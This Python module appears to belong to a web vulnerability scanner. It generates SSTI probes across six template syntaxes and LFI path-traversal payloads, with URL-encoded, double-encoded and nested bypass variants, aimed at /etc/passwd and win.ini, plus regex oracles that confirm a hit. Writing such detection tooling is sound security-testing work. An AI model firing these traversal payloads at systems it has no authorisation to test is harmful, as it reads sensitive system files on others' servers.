"""Deterministic payloads + oracles for SSTI and LFI.

Both classes use a *deterministic* oracle so confirmation is zero-false-positive:

* **SSTI** — inject a multiplication in several template syntaxes. If the response
  contains the COMPUTED product but NOT the literal expression, the server evaluated
  it (template injection → frequently RCE). A random 4×4-digit product is ~7-8 digits,
  so a coincidental match is implausible.
* **LFI** — inject path-traversal toward ``/etc/passwd`` / ``win.ini`` through an
  encoding matrix; the oracle is the file's signature content (``root:…:0:0:`` /
  ``[fonts]``), which a normal parameter value can never produce.
"""

from __future__ import annotations

import random
import re
from dataclasses import dataclass
from typing import Optional


@dataclass(frozen=True)
class SstiProbe:
    payload: str       # the template expression to inject
    product: str       # the expected computed result if evaluated


def ssti_probes(rng: Optional[random.Random] = None) -> list[SstiProbe]:
    """Build SSTI probes across the common template syntaxes (random product)."""
    rng = rng or random.Random()
    a = rng.randint(1000, 9999)
    b = rng.randint(1000, 9999)
    product = str(a * b)
    return [
        SstiProbe(f"{{{{{a}*{b}}}}}", product),   # {{a*b}}     Jinja2 / Twig / Nunjucks
        SstiProbe(f"${{{a}*{b}}}", product),       # ${a*b}      FreeMarker / JSP EL
        SstiProbe(f"#{{{a}*{b}}}", product),       # #{a*b}      Thymeleaf / Ruby slim
        SstiProbe(f"<%= {a}*{b} %>", product),     # <%= a*b %>  ERB
        SstiProbe(f"@({a}*{b})", product),         # @(a*b)      Razor
        SstiProbe(f"*{{{a}*{b}}}", product),       # *{a*b}      Thymeleaf (alt)
    ]


def ssti_confirms(body: str, probe: SstiProbe) -> bool:
    """True iff the engine EVALUATED the expression (product present, literal absent)."""
    return probe.product in body and probe.payload not in body


@dataclass(frozen=True)
class LfiProbe:
    payload: str                 # the traversal/value to inject
    oracle: re.Pattern[str]      # signature the target file's content matches


#: Path-traversal prefixes (depth + encoding/normalization-bypass matrix).
_TRAVERSALS: tuple[str, ...] = (
    "../../../../../../../../",
    "..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f",      # url-encoded slash
    "....//....//....//....//....//....//",            # nested (strip-once bypass)
    "..%252f..%252f..%252f..%252f..%252f..%252f",     # double url-encoded
    "/",                                              # absolute (no traversal needed)
)

_PASSWD = re.compile(r"root:.*?:0:0:")
_WININI = re.compile(r"\[fonts\]|\[extensions\]|\[mci extensions\]", re.I)


def lfi_probes() -> list[LfiProbe]:
    """Build LFI probes for /etc/passwd and Windows win.ini across the matrix."""
    probes: list[LfiProbe] = []
    for trav in _TRAVERSALS:
        probes.append(LfiProbe(f"{trav}etc/passwd", _PASSWD))
    # PHP wrapper (source/file read where traversal is normalized away).
    probes.append(LfiProbe("file:///etc/passwd", _PASSWD))
    # Windows hosts.
    probes.append(LfiProbe("../../../../../../../../windows/win.ini", _WININI))
    probes.append(LfiProbe("..%2f..%2f..%2f..%2f..%2f..%2f..%2fwindows%2fwin.ini", _WININI))
    return probes


def lfi_confirms(body: str, probe: LfiProbe) -> bool:
    """True iff the response body carries the target file's signature content."""
    return bool(probe.oracle.search(body))
